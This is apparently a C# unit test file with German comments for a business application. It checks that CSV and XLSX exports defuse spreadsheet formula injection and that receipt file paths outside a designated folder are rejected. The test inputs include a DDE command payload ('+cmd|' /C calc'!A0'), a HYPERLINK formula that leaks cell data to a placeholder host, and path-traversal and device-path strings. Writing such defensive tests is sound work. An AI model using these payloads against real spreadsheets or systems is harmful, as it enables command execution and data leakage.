using System.IO.Compression;
using System.Text.RegularExpressions;
using Trendo.Core.Business;
using Trendo.Core.Office;
using Xunit;

namespace Trendo.Core.Tests;

/// <summary>T-0820a, Sicherheitsprüfung der Hauptsitzung: (1) Freitexte in CSV und XLSX werden nie zur Formel (Mahnliste, Belegliste, Kalkulation CSV
/// und XLSX) – im Dokument bleibt der Text unverändert; (2) die Belegdatei aus dem Dokument wird nur innerhalb des Ordners „Spesen/Belege“ aufgelöst,
/// UNC-, Geräte- und fremde Pfade werden ohne Dateizugriff abgelehnt.</summary>
public class T0820a_Sicherheit
{
    const string Hyper = "=HYPERLINK(\"http://beispiel.invalid/?d=\"&A1;\"Klick\")";
    static string Tmp() => Directory.CreateDirectory(Path.Combine(TempDir.SystemTemp, "trendo-t0820a-sicher-" + Guid.NewGuid().ToString("N")[..8])).FullName;

    [Fact(DisplayName = "T-0820a Sicherheit: Export-Helfer – = + - @ Tab und Zeilenumbruch am Anfang bekommen ein Apostroph; Zahlen, Beträge und normaler Text bleiben")]
    public void Helfer()
    {
        foreach (var s in new[] { "=1+1", "+49 30 123", "-2+3", "@SUMME(A1)", "\t=1", "\r=1", "\n=1", "  =1", "＝1" }) Assert.Equal("'" + s, ExportZelle.Text(s));
        foreach (var s in new[] { "Beispiel GmbH", "-12,00 €", "-3 %", "+5", "1.250,00", "", "Müller & Söhne" }) Assert.Equal(s, ExportZelle.Text(s));
        Assert.Equal("\"'=1\"\"x\"\"\"", ExportZelle.Csv("=1\"x\""));
        Assert.Equal("'= Materialkosten", ExportZelle.Blatt("= Materialkosten"));
        Assert.Equal("''Zitat", ExportZelle.Blatt("'Zitat"));
    }

    [Fact(DisplayName = "T-0820a Sicherheit: Mahnliste (CSV) – Rechnungsnummer, Kunde und eigener Text mit = + @ werden entschärft, das Dokument bleibt unverändert")]
    public void Mahnliste_csv()
    {
        var b = new MahnBuch();
        var f = Mahnwesen.Anlegen(b, Hyper, "+cmd|' /C calc'!A0", 250m, new DateOnly(2026, 10, 1), true);
        var csv = Mahnwesen.ListeCsv(b, new DateOnly(2026, 11, 20));
        var zeile = csv.Split("\r\n")[1];
        Assert.StartsWith("\"'=HYPERLINK(", zeile);
        Assert.Contains(";\"'+cmd|", zeile);
        Assert.DoesNotMatch(new Regex("(^|;)\"?[=+@]"), zeile);
        Assert.Equal(Hyper, b.Faelle.Single().Rechnung); Assert.Equal("+cmd|' /C calc'!A0", f.Kunde);
    }

    [Fact(DisplayName = "T-0820a Sicherheit: Belegliste (CSV) – Händler und Notiz mit @ und - werden entschärft, Beträge bleiben Zahlen, das Dokument bleibt unverändert")]
    public void Belegliste_csv()
    {
        var b = new SpesenBuch();
        var x = Spesen.NeuerBeleg(b, new DateOnly(2026, 11, 5)); x.Haendler = "@SUMME(1+1)*cmd"; x.Notiz = "-2+3+cmd|' /C calc'!A0"; x.Brutto = 11.9m;
        var csv = Spesen.Csv(b);
        Assert.Contains("\"'@SUMME(1+1)*cmd\"", csv);
        Assert.Contains("\"'-2+3+cmd|", csv);
        Assert.Contains(";11,90;", csv);
        Assert.Equal("@SUMME(1+1)*cmd", b.Belege.Single().Haendler);
    }

    [Fact(DisplayName = "T-0820a Sicherheit: Kalkulation – Variantenname „=HYPERLINK(…)“ (auch von der KI) ist in CSV entschärft und in der XLSX eine Textzelle ohne Formel; Trendos eigene Formeln bleiben")]
    public void Kalkulation_csv_und_xlsx()
    {
        var root = Tmp();
        try
        {
            var b = new KalkBuch();
            var v = new KalkVariante { Id = "v1", Name = Hyper, Material = 100, MaterialGk = 10, Stunden = 2, Stundenlohn = 25, FertigungsGk = 100, Menge = 100, Fixkosten = 1000 };
            var v2 = new KalkVariante { Id = "v2", Name = "-A1+B1", Material = 50, Stunden = 1, Stundenlohn = 20, Menge = 10 };
            b.Varianten.Add(v); b.Varianten.Add(v2); b.Aktiv = v.Id;
            var csv = Kalkulation.Csv(b);
            Assert.StartsWith("\"'=HYPERLINK(", csv);
            Assert.Contains("\"'-A1+B1\"", csv);
            Assert.DoesNotMatch(new Regex("(^|\r\n|;)\"[=+@]"), csv);
            var xlsx = Path.Combine(root, "Kalkulation Müller.xlsx"); Kalkulation.Xlsx(b, xlsx);
            using (var z = ZipFile.OpenRead(xlsx))
            {
                var xml = string.Concat(z.Entries.Where(e => e.FullName.StartsWith("xl/worksheets/", StringComparison.Ordinal) || e.FullName == "xl/sharedStrings.xml")
                    .Select(e => { using var r = new StreamReader(e.Open()); return r.ReadToEnd(); }));
                Assert.DoesNotMatch(new Regex("<f>[^<]*(HYPERLINK|A1\\+B1)", RegexOptions.IgnoreCase), xml); // keine Formel aus dem Namen
                Assert.Contains("<f>", xml);                                                                    // Trendos eigene Formeln sind da
                Assert.Contains("HYPERLINK(", xml);                                                             // der Name steht als Text drin …
                Assert.DoesNotContain("'=HYPERLINK", xml); Assert.DoesNotContain("&apos;=HYPERLINK", xml);       // … ohne sichtbares Apostroph
            }
            var doc = SheetFiles.Open(xlsx); var cmp = doc.Sheets.Single(s => s.Name == "Vergleich");
            Assert.False(cmp.GetOrAdd(1, 0).IsFormula); Assert.False(cmp.GetOrAdd(2, 0).IsFormula);
            Assert.Equal(Hyper, b.Varianten[0].Name);
        }
        finally { Directory.Delete(root, true); }
    }

    [Fact(DisplayName = "T-0820a Sicherheit: Belegpfad – UNC, \\\\?\\, \\\\.\\, „..“, fremde Ordner, Datenströme, „C:datei“ und Gerätenamen werden abgelehnt; Dateiname und Pfad im Belege-Ordner (Umlaute, lang) gehen")]
    public void Belegpfad()
    {
        var root = Tmp();
        try
        {
            var ordner = Directory.CreateDirectory(Path.Combine(root, "Spesen", "Belege")).FullName;
            var draussen = Path.Combine(root, "draußen.pdf"); File.WriteAllText(draussen, "x");
            foreach (var fremd in new[] { @"\\server\freigabe\beleg.pdf", @"\\?\" + draussen, @"\\?\UNC\server\x\b.pdf", @"\\.\PhysicalDrive0", @"\\.\" + draussen, "//server/freigabe/b.pdf", @"/\server\b.pdf",
                         draussen, @"..\draußen.pdf", @"..\..\Spesen\..\draußen.pdf", Path.Combine(ordner, "..", "draußen.pdf"), "beleg.pdf:strom", "C:beleg.pdf", "CON", "nul.pdf", "COM1.jpg", "lpt9.png", "a*b.pdf", "", "   ", ordner })
                Assert.True(Spesen.BelegPfad(fremd, ordner) is null, fremd);
            Assert.Null(Spesen.BelegPfad("beleg.pdf", @"\\server\freigabe\Belege")); // Belege-Ordner im Netz: nichts öffnen
            Assert.Equal(Path.Combine(ordner, "beleg.pdf"), Spesen.BelegPfad("beleg.pdf", ordner));
            Assert.Equal(Path.Combine(ordner, "beleg.pdf"), Spesen.BelegPfad(Path.Combine(ordner, "beleg.pdf"), ordner)); // ältere Dokumente mit vollem Pfad
            var lang = "Quittung Bäckerei Müller " + new string('x', 200) + ".pdf";
            var p = Spesen.BelegPfad(lang, ordner); Assert.Equal(Path.Combine(ordner, lang), p);
            File.WriteAllText(p!, "beleg"); Assert.True(File.Exists(p)); // langer Pfad > 260 Zeichen geht
            // Prüfung: fremder Pfad → verständlicher Hinweis, ohne die fremde Datei als „da“ zu werten
            var b = new SpesenBuch();
            var x = Spesen.NeuerBeleg(b, new DateOnly(2026, 11, 5)); x.Haendler = "Beispiel Markt"; x.Brutto = 10; x.Datei = draussen;
            Assert.Contains(Spesen.Pruefen(b, ordner), h => h.Id == x.Id && h.Text.Contains("aus Sicherheitsgründen"));
            x.Datei = @"\\server\freigabe\beleg.pdf";
            Assert.Contains(Spesen.Pruefen(b, ordner), h => h.Id == x.Id && h.Text.Contains("aus Sicherheitsgründen"));
            x.Datei = lang;
            Assert.DoesNotContain(Spesen.Pruefen(b, ordner), h => h.Id == x.Id && (h.Text.Contains("Sicherheitsgründen") || h.Text.Contains("nicht mehr da")));
        }
        finally { Directory.Delete(root, true); }
    }
}
